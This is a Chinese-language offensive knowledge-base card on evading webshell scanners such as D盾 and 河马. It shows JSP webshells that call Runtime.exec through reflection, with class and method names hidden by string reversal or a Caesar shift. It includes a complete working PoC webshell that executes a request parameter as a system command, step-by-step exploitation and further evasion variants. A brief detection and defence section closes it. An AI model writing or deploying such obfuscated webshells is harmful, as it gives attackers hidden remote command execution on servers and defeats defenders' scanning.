---
id: web-java-rce-jsp-webshell-reflection-string-obfuscation-evasion
title: JSP WebShell 源码级免杀：反射调用 Runtime.exec，字符串反转/凯撒移位隐藏类名与方法名，绕过 D盾/河马的关键字查杀
type: scenario
domain: web
path: web/java/rce
technique: jsp-webshell-reflection-string-obfuscation-evasion
tags:
- java
- jsp
- webshell
- av-evasion
- reflection
- obfuscation
- dshield
- tomcat
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1096
  verified_at: '2026-12-12T23:16:33+08:00'
  notes: 已通读全文并逐张核对图04/05/07/09/11/12：基础马被D盾判执行exec后门且河马发现1个后门、Sangfor未报；反射执行链Class.forName/getDeclaredMethod/getMethod/invoke触发calc；反射版test2.jsp被D盾标级别2可疑文件而河马0后门；反转函数与凯撒estr逐字符-2代码、test4.jsp?cmd=ipconfig回显均与卡片一致。卡片已如实表述反射版仍被D盾标可疑而非完全免杀。dedup仅自身duplicate，其余11个related为BCEL/Nashorn/自定义类加载器等不同链，无重复。标题/别名/正文无CTF或比赛名、无sources字段；原文未给组件版本，不设affected_versions。未复跑任何PoC。
url: /docs/web/java/rce/web-java-rce-jsp-webshell-reflection-string-obfuscation-evasion/
draft: false
kb_aliases:
- JSP webshell 免杀
- 反射调用 Runtime
- 字符串反转免杀
- 凯撒移位免杀
- D盾绕过
- 河马绕过
- 冰蝎马反射改写
- java 反射绕杀软
---

## 一句话结论

静态 webshell 查杀（D盾、河马、WAF 规则）主要匹配源码/字节码中的 `Runtime.getRuntime`、`exec`、`cmd.exe`、`Process` 等关键字；把命令执行改成 `Class.forName("java.lang.Runtime")` + `getMethod("getRuntime"/"exec")` + `invoke` 的反射链，再把类名/方法名字符串用「反转」或「凯撒移位」编码、运行时再还原，就能去掉这些可匹配的字面量——实测基础冰蝎/一句话马被 D盾和河马直接报后门，而反射版仅被 D盾标为「可疑文件」、河马 0 检出，命令仍可正常执行。

## 原理

- **查杀引擎的匹配面**：JSP 源码与编译后的 class 都保留字符串常量。`Runtime.getRuntime().exec(...)` 这类调用会同时暴露类名、方法名与参数结构，规则/模型容易命中；河马、D盾等对这类已知 webshell 形态匹配度高。
- **反射打断静态特征**：`Class.forName("java.lang.Runtime")`、`getDeclaredMethod("getRuntime")`、`getDeclaredMethod("exec", String.class)`、`Method.invoke` 组合后，源码里不再出现直接的 `Runtime.getRuntime().exec` 调用链；执行等价的字节码，但静态扫描看到的是通用反射 API。
- **字符串二次隐藏**：反射 API 本身也可能被规则识别，于是把 `"java.lang.Runtime"`、`"getRuntime"`、`"exec"` 用简单可逆变换藏起来：
  - 反转：`reverseStr("emitnuR.gnal.avaj")` → `"java.lang.Runtime"`；
  - 凯撒移位：每个字符 `+2` 得到 `"lcxc0ncpi0Twpvkog"`，运行时 `-2` 还原（`.` 也会被移位成 `0`）。
  还原函数放在 JSP 声明区 `<%! %>`，执行时先解码再 `Class.forName/getMethod/invoke`，源码里没有明文类名/方法名。
- **为什么仍可能被扫出**：D盾会对反射+执行参数组合给出「可疑文件」级别提示（不是直接后门判定）；Sangfor Antibot 对基础马也未报（不同引擎能力差异大）。免杀是“降低检出概率”，不是“对所有引擎不可见”；运行时进程创建、RASP、WAF 行为规则仍能发现。
- **只影响静态查杀**：该手法不改变命令执行的本质（最终仍 `exec`），也不针对流量加密；配合冰蝎式 AES 加密流量可再降低流量侧特征（见关联卡）。

## 触发条件

- 已有 JSP webshell 落地能力（文件上传/包含/写文件），目标容器为 Tomcat 等支持 JSP 的 Java Web 服务。
- 目标 web 目录被 D盾/河马/云 WAF 等静态扫描，需要降低 webshell 特征。
- 目标 JDK 支持反射（所有版本）；不需要额外依赖。
- 攻击者接受“执行仍会被主机侧行为监控发现”的边界。

## 利用步骤

1. 编写反射执行链：`Class.forName("java.lang.Runtime")` → `getDeclaredMethod("getRuntime")` → `invoke(null)` 取实例 → `getDeclaredMethod("exec", String.class)` → `invoke(runtime, cmd)`。
2. 把三个字符串用反转或凯撒移位编码；在 JSP `<%! %>` 中定义对应的解码函数（如 `reverseStr`、`estr` 逐字符 -2）。
3. 读取请求参数（如 `cmd`/`x`），解码类名/方法名后反射执行，读取 `Process.getInputStream` 回显到页面（`<pre>` 包裹）。
4. 上传后访问 `?cmd=whoami/ipconfig` 验证执行；用 D盾/河马对文件扫描，确认不再被判定为后门（可能仍显示“可疑”）。
5. 若仍被检出，继续变换：类名拆分拼接、Base64/十六进制编码、把反射调用拆到多个方法和异常路径、用冰蝎式加密载荷动态 `defineClass` 加载。

## PoC

```jsp
<%@ page contentType="text/html;charset=UTF-8" language="java" %>
<%@ page import="java.lang.reflect.Method" %>
<%! public static String reverseStr(String str){
      String r=""; for(int i=0;i<str.length();i++){ r=str.charAt(i)+r; } return r; } %>
<%
  String x = request.getParameter("x");
  if(x != null){
    Class rt = Class.forName(reverseStr("emitnuR.gnal.avaj"));      // java.lang.Runtime
    Method gr = rt.getMethod(reverseStr("emitnuRteg"));             // getRuntime
    Method ex = rt.getMethod(reverseStr("cexe"), String.class);     // exec
    Process e = (Process) ex.invoke(gr.invoke(null), x);
    java.io.InputStream in = e.getInputStream();
    byte[] b = new byte[2048]; int n;
    out.print("<pre>");
    while((n = in.read(b)) != -1){ out.println(new String(b, 0, n)); }
    out.print("</pre>");
  }
%>
```

```java
// 凯撒移位变体：每个字符 +2 编码，运行时 -2 还原
public static String estr(String str){
    String line="";
    for(int i=0;i<str.length();i++){ line += (char)(str.charAt(i) - 2); }
    return line;
}
// Class.forName(estr("lcxc0ncpi0Twpvkog")) // java.lang.Runtime
```

## 变体与关联

- **BCEL 字节码变体**：把恶意类编译后 BCEL 编码，用 `com.sun.org.apache.bcel.internal.util.ClassLoader.loadClass("$$BCEL$$...")` 加载，源码中无命令执行关键字；见 [[web-java-classloader-bcel-utility-encode-loadclass-primitive]] 与包装链 [[web-java-classloader-servicefinder-base64data-bcel-wrapper-webshell]]。
- **自定义 ClassLoader 变体**：把 Base64 class 在 `findClass/defineClass` 中加载，再反射调用 `Eval`；冰蝎式载荷组装见 [[web-java-classloader-behinder-bytecode-payload-assembly]]。
- **冰蝎马反射改写**：经典冰蝎 JSP 马用 `Cipher`/`SecretKeySpec` 解密 `p` 参数后 `defineClass`；把 `SecretKeySpec`、`Cipher`、`doFinal` 的获取改成 `Class.forName`+`getMethod` 反射（并用当前线程 `contextClassLoader`），同样是为了去掉静态可匹配的调用链。
- **编译型变体**：JSP 内 `ToolProvider.getSystemJavaCompiler` 运行时编译源码再加载，见 [[web-java-rce-jsp-javac-runtime-compile-class-webshell]]。
- **边界**：静态查杀只是其中一层；RASP、进程创建审计、JSP 文件完整性监控、WAF 行为规则仍可发现；不同引擎/版本检出差异大，需以目标环境实测为准。

## 检测与防御

- **检测**：扫描 JSP 中出现 `Class.forName`+`getMethod`+`invoke` 反射链（尤其配合字符串逐字符运算/反转函数）、运行期 `ProcessBuilder`/`Runtime.exec` 由 JSP 进程发起、web 目录新增 JSP；D盾“可疑文件”级别也要人工复核，不能只看“后门”级别。
- **防御**：web 目录只读、禁止 JSP 写入与动态编译；部署 RASP/主机行为监控（父进程为 Tomcat 的 `cmd.exe`/`/bin/sh`）；开启文件完整性监控与 webshell 定期扫描；最小化 JSP 使用、及时清理上传目录。
